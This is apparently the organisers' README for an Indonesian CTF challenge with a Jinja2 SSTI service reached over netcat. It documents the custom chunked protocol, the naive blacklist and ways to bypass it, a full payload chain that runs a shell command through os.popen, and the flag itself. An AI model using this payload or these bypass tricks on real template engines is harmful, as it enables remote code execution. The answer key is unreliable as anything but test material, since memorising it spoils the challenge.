# SSTI Sahur Blackbox (Netcat)

Challenge blackbox SSTI dengan interface super minimal:

```text
$ nc <host> 835
>>
```

Tidak ada banner, tidak ada help menu. Hanya prompt `>>`.

## Flag

`RAMADHANCTF{congrats_kamu_menang_melawan_blacklist_anak_magang}`

## Konsep Utama

- Peserta tidak dapat source code.
- Peserta wajib mengirim command protokol custom yang panjang.
- Template Jinja2 dirakit dari base64 chunk.
- Setelah `LOCK`, template dirender dengan sink rentan:
  - `Template(user_tpl).render(user="guest")`
- Ada blacklist naif yang bisa di-bypass.

## Protokol Service

Urutan command yang valid:

1. `AUTH guest:guest`
2. `MODE J2`
3. `PUSH <idx4>:<b64chunk>:<crc32hex>` (berulang)
4. `LOCK <sha256_semua_b64_chunk>`
5. `RENDER`
6. `QUIT` (opsional)

Aturan:

- `idx4` harus urut `0001`, `0002`, dst.
- Panjang tiap chunk base64 maksimum 32 karakter.
- CRC32 dihitung dari string `b64chunk` (bukan dari data decode).
- Hash `LOCK` dihitung dari gabungan seluruh `b64chunk`.
- Batas command per koneksi: 16.
- Timeout sesi: 90 detik.

## Blacklist Naif

Template akan di-reset jika mengandung:

- Token: `os`, `import`, `cat`, `flag`, `read`
- Karakter: `.`, `_`, `[`, `]`

Karena blacklist hanya substring check, payload masih bisa bypass dengan:

- Hex escape underscore: `\x5f`
- String split: `'o''s'`, `'im''port'`, `'c''at'`, `'re''ad'`, `'fl''ag'`
- Akses atribut via `attr(...)` (tanpa dot notation)

## Intended Payload (contoh)

```jinja2
{{cycler|attr('\x5f\x5finit\x5f\x5f')|attr('\x5f\x5fglobals\x5f\x5f')|attr('get')('\x5f\x5fbuiltins\x5f\x5f')|attr('get')('\x5f\x5fim''port\x5f\x5f')('o''s')|attr('po''pen')('c''at fl''ag*')|attr('re''ad')()}}
```

## Struktur File

- `server.py`: TCP server blackbox + parser command + sink SSTI.
- `flag.txt`: file flag.
- `requirements.txt`: dependency Python.
- `Dockerfile`: image challenge.
- `docker-compose.yml`: deployment port 835 + `restart: unless-stopped`.
- `solve/solve.py`: solver panitia otomatis.
- `solve/intended-solve.md`: alur solve ringkas.

## Jalankan Lokal (Docker Compose)

```bash
cd /root/ramadhan_blackbox_ssti_835
docker compose up -d --build
```

Cek koneksi:

```bash
nc 127.0.0.1 835
```

Stop:

```bash
docker compose down
```

## Jalankan Solver

```bash
cd /root/ramadhan_blackbox_ssti_835
python3 solve/solve.py 127.0.0.1 835
```

Jika sukses, solver menampilkan flag `RAMADHANCTF{...}`.
